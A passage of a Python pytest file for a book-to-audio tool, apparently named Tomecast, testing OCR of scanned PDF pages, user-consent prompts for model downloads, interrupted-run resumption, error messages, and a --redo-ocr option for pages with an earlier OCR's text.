    assert "Reading 3 scanned pages with OCR: under 1 min here." in out  # the card's time
    said = (
        "The graphics card didn't answer in time, so Tomecast reads the pages on the CPU.\n"
        "Reading the pages on the CPU (8 threads): about 1 min here.\n"
    )
    assert said in out
    assert out.count("didn't answer in time") == 1


def test_ctrl_c_while_reading_pages_keeps_them_and_the_next_run_carries_on(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    def interrupt(call: int) -> None:
        if call == 1:
            raise KeyboardInterrupt

    no_real_ocr(monkeypatch, FakeReader(SCANNED, before=interrupt))
    path = _scan_pdf(tmp_path)

    assert cli.main(["convert", str(path), "--ocr"]) == 130
    out = capsys.readouterr().out
    assert "The pages read so far are saved. Run the same command again to continue." in out

    rest = FakeReader(SCANNED[1:])
    no_real_ocr(monkeypatch, rest)
    assert cli.main(["convert", str(path), "--ocr"]) == 0
    assert "(1 page read already)" in capsys.readouterr().out
    assert rest.calls == 2
    assert " ".join(FakeKokoro.texts).split() == " ".join(SCANNED).split()


def test_a_page_read_only_in_part_is_named_and_its_text_kept(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    no_real_ocr(monkeypatch, PageReader([SCANNED[0], LOOP, SCANNED[2]]))

    assert cli.main(["convert", str(_scan_pdf(tmp_path)), "--ocr"]) == 0

    out = capsys.readouterr().out
    # Named before the voice starts, and again in the notes at the end.
    note = "Note: Scanned page 2 couldn't be read cleanly.\n"
    assert out.count(note) == 2
    assert out.index(note) < out.index("Converting “A Scan”")
    spoken = " ".join(FakeKokoro.texts)
    assert "eighty-seven" in spoken and "howl" in spoken


def test_ocr_that_fails_is_reported_without_a_traceback(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    def fail(call: int) -> None:
        raise LlamaServerError("page 1: llama-server isn't running")

    no_real_ocr(monkeypatch, FakeReader(SCANNED, before=fail))

    assert cli.main(["convert", str(_scan_pdf(tmp_path)), "--ocr"]) == 1

    error = capsys.readouterr().err
    assert "OCR failed: page 1: llama-server isn't running" in error
    assert "Traceback" not in error


def test_a_picture_page_in_a_text_pdf_is_named_and_read_with_ocr(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    words = ["It began.", "It went on.", "It ended.", "That was all."]
    pages = [PageBuilder().paragraph([text]).page for text in words]
    pages.insert(2, PageBuilder().picture(0, 0, PAGE_WIDTH, PAGE_HEIGHT).page)
    path = build_pdf(tmp_path / "plate.pdf", pages, title="A Plate")

    assert cli.main(["convert", str(path)]) == 0
    out = capsys.readouterr().out
    # Named before the voice starts, with how to read it, and again in the notes at the end
    # (pdf-PDF-24: never left out silently).
    note = "Note: Page 3 is a picture with no text, so it wasn't read. It may need OCR.\n"
    assert out.count(note) == 2
    hint = "Note: run again with --ocr to read page 3 with OCR.\n"
    assert out.count(hint) == 1
    assert out.index(note) < out.index(hint) < out.index("Converting “A Plate”")

    no_real_ocr(monkeypatch, FakeReader(["Della counted it."]))
    FakeKokoro.texts = []
    assert cli.main(["convert", str(path), "--ocr", "--force"]) == 0
    expected = "It began. It went on. Della counted it. It ended. That was all."
    assert " ".join(FakeKokoro.texts).split() == expected.split()


def test_when_ocr_fails_on_a_text_pdf_s_picture_pages_the_rest_is_read_and_they_are_named(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """A mostly-text PDF doesn't need OCR for its pages with text: when OCR fails (llama-server,
    a download), the book is read without the picture pages, which stay named, as
    --ai-layout falls back to the usual reader. A whole scan has nothing to fall back on."""
    words = ["It began.", "It went on.", "It ended.", "That was all."]
    pages = [PageBuilder().paragraph([text]).page for text in words]
    pages.insert(2, PageBuilder().picture(0, 0, PAGE_WIDTH, PAGE_HEIGHT).page)
    path = build_pdf(tmp_path / "plate.pdf", pages, title="A Plate")

    def fail(call: int) -> None:
        raise LlamaServerError("page 3: llama-server isn't running")

    no_real_ocr(monkeypatch, FakeReader(["Della counted it."], before=fail))

    assert cli.main(["convert", str(path), "--ocr"]) == 0

    captured = capsys.readouterr()
    assert (
        "Note: OCR couldn't be used, so page 3 is left out and the rest of plate.pdf is read "
        "as usual (run again to try OCR again):\n  OCR failed: page 3: llama-server isn't "
        "running\n  The pages read so far are saved.\n"
    ) in captured.err
    note = "Note: Page 3 is a picture with no text, so it wasn't read. It may need OCR.\n"
    assert captured.out.count(note) == 2  # before the voice starts, and in the notes at the end
    assert "run again with --ocr" not in captured.out
    expected = "It began. It went on. It ended. That was all."
    assert " ".join(FakeKokoro.texts).split() == expected.split()


def test_a_no_to_the_ocr_download_still_stops_a_text_pdf_with_picture_pages(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(ocr, "layout_extra_missing", lambda: None)  # none on CI's Python 3.15
    pages = [PageBuilder().paragraph([text]).page for text in ("It began.", "It ended.")]
    pages.insert(1, PageBuilder().picture(0, 0, PAGE_WIDTH, PAGE_HEIGHT).page)
    path = build_pdf(tmp_path / "plate.pdf", pages, title="A Plate")
    _at_a_terminal(monkeypatch)
    monkeypatch.setattr("builtins.input", lambda prompt="": "n")

    assert cli.main(["convert", str(path), "--ocr"]) == 1

    assert "nothing was downloaded, so the scanned pages can't be read" in capsys.readouterr().err
    assert not FakeKokoro.texts


def test_keep_page_numbers_says_what_it_cannot_bring_back_on_scanned_pages(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    no_real_ocr(monkeypatch, FakeReader(SCANNED))

    arguments = ["convert", str(_scan_pdf(tmp_path)), "--ocr", "--keep-page-numbers"]
    assert cli.main(arguments) == 0

    note = (
        "Note: on the scanned pages, the running heads and page numbers the layout model is "
        "sure of aren't read, so --keep-page-numbers keeps only the others there.\n"
    )
    assert capsys.readouterr().err.count(note) == 1
    assert cli.main([*arguments[:3], "--force"]) == 0
    assert note not in capsys.readouterr().err


def test_ocr_without_the_layout_extra_is_refused_before_anything_downloads(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    command = manifest.OCR_ADDON.install_extra
    why = ocr.LAYOUT_EXTRA_MISSING.format(command=command)
    monkeypatch.setattr(ocr, "layout_extra_missing", lambda: why)

    assert cli.main(["convert", str(_scan_pdf(tmp_path)), "--ocr", "--yes"]) == 1

    error = capsys.readouterr().err
    assert "needs Tomecast's 'layout' extra" in error
    assert command.startswith("uv tool install --managed-python") and command in error
    assert not (tmp_path / "data" / "models").exists()


# --- The downloads, asked about once, before OCR starts ---------------------------------------


def _small_asset(tmp_path: Path, name: str, **kwargs: Any) -> Asset:
    """A small file to "download", from a file:// URL."""
    source = tmp_path / f"{name}.source"
    source.write_bytes(name.encode() * 50)
    sha256 = hashlib.sha256(source.read_bytes()).hexdigest()
    return Asset(name, source.as_uri(), sha256, source.stat().st_size, f"models/{name}", **kwargs)


class _Questions:
    """Answers the download questions, and keeps what had been read by OCR at each."""

    def __init__(self, reader: FakeReader, answer: str) -> None:
        self.reader, self.answer = reader, answer
        self.asked: list[int] = []

    def __call__(self, prompt: object = "") -> str:
        self.asked.append(self.reader.calls)
        return self.answer


def _first_run(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, answer: str = "y"
) -> tuple[FakeReader, _Questions]:
    """A first run at a terminal: OCR's model, the voice's and the AI cleanup's aren't there."""
    reader = FakeReader(SCANNED)
    no_real_ocr(monkeypatch, reader)
    monkeypatch.setattr(ocr, "needs_download", downloads.needs_download)
    monkeypatch.setattr(ocr, "prepare_downloads", downloads.prepare)
    pages, voice = _small_asset(tmp_path, "ocr-model"), _small_asset(tmp_path, "voice-model")
    monkeypatch.setattr(ocr, "assets", lambda root, use_gpu: (pages,))
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (voice,))
    _at_a_terminal(monkeypatch)
    questions = _Questions(reader, answer)
    monkeypatch.setattr("builtins.input", questions)
    return reader, questions


def test_a_first_run_with_ocr_asks_once_about_everything_before_any_page_is_read(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    reader, questions = _first_run(monkeypatch, tmp_path)

    assert cli.main(["convert", str(_scan_pdf(tmp_path)), "--ocr"]) == 0

    assert questions.asked == [0]  # one question, with no page read yet
    assert reader.calls == 3
    out = capsys.readouterr().out
    assert out.count("needs to download these once:") == 1
    assert out.index("voice-model") < out.index("Reading the pages on the CPU")
    assert out.count("  • ocr-model") == out.count("  • voice-model") == 1
    assert (tmp_path / "data" / "models" / "voice-model").is_file()
    assert " ".join(FakeKokoro.texts).split() == " ".join(SCANNED).split()


def test_a_no_to_the_voice_s_files_stops_before_any_page_is_read(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """OCR's files are here, and only the voice's are missing: asked about first all the same."""
    reader, questions = _first_run(monkeypatch, tmp_path, answer="n")
    monkeypatch.setattr(ocr, "assets", lambda root, use_gpu: ())

    assert cli.main(["convert", str(_scan_pdf(tmp_path)), "--ocr"]) == 1

    assert questions.asked == [0]
    assert reader.calls == 0
    assert "nothing was downloaded, so the book can't be converted" in capsys.readouterr().err


def test_without_a_terminal_or_yes_ocr_never_starts_if_the_voice_needs_downloading(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    reader, questions = _first_run(monkeypatch, tmp_path)
    monkeypatch.setattr(ocr, "assets", lambda root, use_gpu: ())
    monkeypatch.setattr("sys.stdin.isatty", lambda: False)

    assert cli.main(["convert", str(_scan_pdf(tmp_path)), "--ocr"]) == 1

    assert reader.calls == 0 and questions.asked == []
    captured = capsys.readouterr()
    assert "  • voice-model" in captured.out
    assert "downloads are needed; run again with --yes to allow them" in captured.err


def test_the_ai_add_ons_files_are_in_the_one_question_with_their_licence(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    from tomecast.ai import cleanup_pass

    reader, questions = _first_run(monkeypatch, tmp_path)
    tidy = _small_asset(tmp_path, "tidy-model")
    monkeypatch.setattr(cli, "LFM3_QAD_Q4_0", tidy)
    asked_again: list[bool] = []

    def run_pass(book: Any, root: Path, *, consent: Any, **kwargs: object) -> Any:
        asked_again.append(consent([tidy], False))
        return cleanup_pass.PassResult(book, None)

    monkeypatch.setattr(cleanup_pass, "run_pass", run_pass)

    assert cli.main(["convert", str(_scan_pdf(tmp_path)), "--ocr", "--ai-cleanup"]) == 0

    assert questions.asked == [0] and reader.calls == 3
    assert asked_again == [True]  # agreed to already
    out = capsys.readouterr().out
    assert "  • tidy-model" in out and "LFM Open License v1.0" in out


def test_a_no_to_the_ai_cleanup_alone_still_makes_the_book_and_isnt_asked_again(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """The book can be made without the AI cleanup pass, so a no to its files, when nothing
    else is missing, only turns the pass off, as it does without OCR."""
    from tomecast.ai import cleanup_pass

    reader, questions = _first_run(monkeypatch, tmp_path, answer="n")
    monkeypatch.setattr(ocr, "assets", lambda root, use_gpu: ())
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: ())
    tidy = _small_asset(tmp_path, "tidy-model")
    monkeypatch.setattr(cli, "LFM3_QAD_Q4_0", tidy)
    monkeypatch.setattr(cleanup_pass, "assets_for", lambda root, card: (tidy, tidy))

    assert cli.main(["convert", str(_scan_pdf(tmp_path)), "--ocr", "--ai-cleanup"]) == 0

    assert questions.asked == [0] and reader.calls == 3
    assert "cleaned by the rules alone" in capsys.readouterr().err
    assert " ".join(FakeKokoro.texts).split() == " ".join(SCANNED).split()


def test_a_no_to_an_engine_update_before_ocr_keeps_the_build_in_use_and_goes_on(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    reader, questions = _first_run(monkeypatch, tmp_path, answer="n")
    monkeypatch.setattr(ocr, "assets", lambda root, use_gpu: ())
    update, in_use = _engine_update(tmp_path)
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (update,))

    assert cli.main(["convert", str(_scan_pdf(tmp_path)), "--ocr"]) == 0

    assert questions.asked == [0] and reader.calls == 3
    assert "Tomecast will keep using the version it has." in capsys.readouterr().out
    assert build_in_use(update, tmp_path / "data") == in_use


# --- Reading an earlier OCR's pages again (--redo-ocr) ----------------------------------------

OLD = [
    "One dollar and eighty-seven cents. Tbat was all.",
    "Tbree times Delia counted it. And the next day would be Cbristmas.",
    "Tbere was clearly notbing to do but flop down on the sbabby little coucb and bowl.",
]


def _searchable_scan(tmp_path: Path, text_pages: Sequence[str] = ()) -> Path:
    """Three scanned pages with an earlier OCR's text, invisible, over their pictures, after
    ``text_pages``, which are digital."""
    pages = [PageBuilder().paragraph([text]).page for text in text_pages]
    for text in OLD:
        page = PageBuilder().picture(0, 0, PAGE_WIDTH, PAGE_HEIGHT).page
        words = text.split()
        for number in range(0, len(words), 8):
            part = " ".join(words[number : number + 8])
            y = 560 - 2 * number
            page.lines.append(Line(MARGIN, y, spans(part), invisible=True))
        pages.append(page)
    return build_pdf(tmp_path / "searchable.pdf", pages, title="A Searchable Scan")


REDO_NOTE = "with text from an earlier OCR, which can have mistakes."


def _spoken() -> list[str]:
    return " ".join(FakeKokoro.texts).split()


@pytest.mark.parametrize("switches", [["--redo-ocr"], ["--ocr", "--redo-ocr"]])
def test_redo_ocr_reads_an_earlier_ocrs_pages_again_and_leaves_digital_text_alone(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
    switches: list[str],
) -> None:
    reader = FakeReader(SCANNED)
    no_real_ocr(monkeypatch, reader)
    path = _searchable_scan(tmp_path, ["The magi, as you know, were wise men."])

    assert cli.main(["convert", str(path), *switches]) == 0

    assert reader.calls == 3  # not the digital page
    assert _spoken() == " ".join(["The magi, as you know, were wise men.", *SCANNED]).split()
    out = capsys.readouterr().out
    assert "Reading 3 scanned pages with OCR" in out
    assert REDO_NOTE not in out


@pytest.mark.parametrize("switches", [[], ["--ocr"]])
def test_a_scan_with_an_earlier_ocrs_text_reads_as_before_with_one_note_naming_redo_ocr(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
    switches: list[str],
) -> None:
    _eight_threads(monkeypatch, tmp_path)
    reader = FakeReader([])
    no_real_ocr(monkeypatch, reader)

    assert cli.main(["convert", str(_searchable_scan(tmp_path)), *switches]) == 0

    captured = capsys.readouterr()
    note = (
        "Note: 3 of the 3 pages are scans with text from an earlier OCR, which can have "
        "mistakes. To read them again with OCR, run again with --redo-ocr (about 1 min here).\n"
    )
    assert captured.out.count(note) == 1
    assert (captured.out + captured.err).count("--redo-ocr") == 1
    assert reader.calls == 0
    assert _spoken() == " ".join(OLD).split()


def test_a_digital_pdf_gets_no_note_about_an_earlier_ocr(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """Nor does a PDF with only a few such pages (a scanned letter in a report, say)."""
    assert cli.main(["convert", str(_pdf(tmp_path))]) == 0
    few = _searchable_scan(tmp_path, ["It began.", "It went on.", "It ended."])
    assert cli.main(["convert", str(few)]) == 0
    captured = capsys.readouterr()
    assert "--redo-ocr" not in captured.out + captured.err


def test_redo_ocr_on_a_book_with_no_earlier_ocrs_text_says_so_and_reads_it_as_usual(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    no_real_ocr(monkeypatch, FakeReader([]))

    assert cli.main(["convert", str(_epub(tmp_path)), "--redo-ocr"]) == 0

    note = "Note: --redo-ocr found no pages in story.epub with text from an earlier OCR"
    assert capsys.readouterr().err.count(note) == 1
    assert "It ended without a period" in " ".join(FakeKokoro.texts)


def test_when_redoing_ocr_fails_the_old_text_is_read_and_it_says_so(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    def fail(call: int) -> None:
        if call == 1:  # partway: the second page
            raise LlamaServerError("page 3: llama-server isn't running")

    no_real_ocr(monkeypatch, FakeReader(SCANNED, before=fail))
    path = _searchable_scan(tmp_path, ["The magi, as you know, were wise men."])

    assert cli.main(["convert", str(path), "--redo-ocr"]) == 0

    err = capsys.readouterr().err
    assert (
        "Note: OCR couldn't be used, so the old text on pages 2–4 is read and the rest of "
        "searchable.pdf is read as usual (run again to try OCR again):\n  OCR failed: page 3: "
        "llama-server isn't running\n"
    ) in err
    assert _spoken() == " ".join(["The magi, as you know, were wise men.", *OLD]).split()


def test_a_page_ocr_reads_little_of_keeps_its_old_text_and_is_named(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """The layout model takes a page's text for a picture, say: the text it had isn't lost."""
    no_real_ocr(monkeypatch, FakeReader([SCANNED[0], "Three times.", SCANNED[2]]))

    assert cli.main(["convert", str(_searchable_scan(tmp_path)), "--redo-ocr"]) == 0

    assert _spoken() == " ".join([SCANNED[0], OLD[1], SCANNED[2]]).split()
    note = (
        "Note: OCR read less on page 2 than the text already in the PDF, so that text is read "
        "there.\n"
    )
    assert capsys.readouterr().out.count(note) == 2  # before the voice starts, and at the end


def test_a_page_read_again_only_in_part_is_named(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    loop = f"{SCANNED[1]} {LOOP}"
    no_real_ocr(monkeypatch, PageReader([SCANNED[0], loop, SCANNED[2]]))

    assert cli.main(["convert", str(_searchable_scan(tmp_path)), "--redo-ocr"]) == 0

    assert "Note: Scanned page 2 couldn't be read cleanly.\n" in capsys.readouterr().out
    assert "Della counted it." in " ".join(FakeKokoro.texts)


def test_redo_ocr_reads_a_pdf_whose_old_text_cant_be_read(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """The old text is set sideways, so the PDF is refused: its pictures can still be read."""
    pages = []
    for text in OLD:
        page = PageBuilder().picture(0, 0, PAGE_WIDTH, PAGE_HEIGHT).page
        page.lines.append(Line(200, 100, spans(text), angle=90, invisible=True))
        pages.append(page)
    path = build_pdf(tmp_path / "sideways.pdf", pages, title="Sideways")
    assert cli.main(["convert", str(path)]) == 1
    assert "sideways" in capsys.readouterr().err

    no_real_ocr(monkeypatch, FakeReader(SCANNED))
    assert cli.main(["convert", str(path), "--redo-ocr"]) == 0
    assert _spoken() == " ".join(SCANNED).split()


def test_redo_ocr_on_a_scan_with_some_old_text_reads_every_page_once(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Most of the pages have no text, so it's a scan; the last has an earlier OCR's."""
    pages = [PageBuilder().picture(0, 0, PAGE_WIDTH, PAGE_HEIGHT).page for _ in range(3)]
    pages[2].lines.append(Line(MARGIN, 500, spans(OLD[2][:50]), invisible=True))
    path = build_pdf(tmp_path / "scan.pdf", pages, title="A Scan")
    reader = FakeReader(SCANNED)
    no_real_ocr(monkeypatch, reader)

    assert cli.main(["convert", str(path), "--redo-ocr"]) == 0

    assert reader.calls == 3
    assert _spoken() == " ".join(SCANNED).split()


def test_doctor_lists_the_ocr_add_on_without_downloading_it(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    assert manifest.OCR_ADDON in manifest.ADDONS
    assert manifest.OCR_ADDON.assets == manifest.OCR_ASSETS

    assert cli.main(["doctor"]) == 0

    size = cli._megabytes(sum(asset.size for asset in manifest.OCR_ASSETS))
    assert (
        f"  --ocr, OCR for scanned PDFs (MiniCPM-OCR 1.0): not installed ({size}, Apache 2.0; "
        "downloaded when first used, after asking)"
    ) in capsys.readouterr().out
    assert not (tmp_path / "data" / "models").exists()
